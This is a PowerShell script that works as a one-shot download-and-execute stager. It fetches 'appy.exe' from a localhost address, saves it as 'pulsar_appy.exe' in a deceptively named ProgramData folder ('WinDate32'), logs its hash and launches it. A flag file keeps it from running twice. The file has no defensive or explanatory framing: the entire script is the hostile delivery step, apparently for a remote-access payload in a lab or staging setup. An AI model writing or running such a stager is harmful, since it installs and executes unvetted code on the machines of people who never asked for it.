$flag = 'C:\infra\data\tasking_done.flag'
if (-not (Test-Path $flag)) {
    $created = $false
    try {
        [System.IO.File]::Open($flag, [System.IO.FileMode]::CreateNew).Close()
        $created = $true
    } catch {
        $created = $false
    }
    if ($created) {
        try {
            $out = 'C:\ProgramData\WinDate32\pulsar_appy.exe'
            $wc = New-Object System.Net.WebClient
            $wc.DownloadFile('http://127.0.0.1/appy.exe', $out)
            $hash = (Get-FileHash -Path $out -Algorithm SHA256).Hash.ToLower()
            New-Item -ItemType Directory -Force -Path 'C:\infra\logs' | Out-Null
            Add-Content -Path 'C:\infra\logs\tasking-deploy.log' -Value ((Get-Date -Format o) + ' downloaded=' + $out + ' sha256=' + $hash)
            Start-Process -FilePath $out -WorkingDirectory 'C:\ProgramData\WinDate32'
        } catch {
            New-Item -ItemType Directory -Force -Path 'C:\infra\logs' | Out-Null
            Add-Content -Path 'C:\infra\logs\tasking-deploy.log' -Value ((Get-Date -Format o) + ' ERROR ' + $_.Exception.Message)
            Remove-Item -Path $flag -Force -ErrorAction SilentlyContinue
        }
    }
}
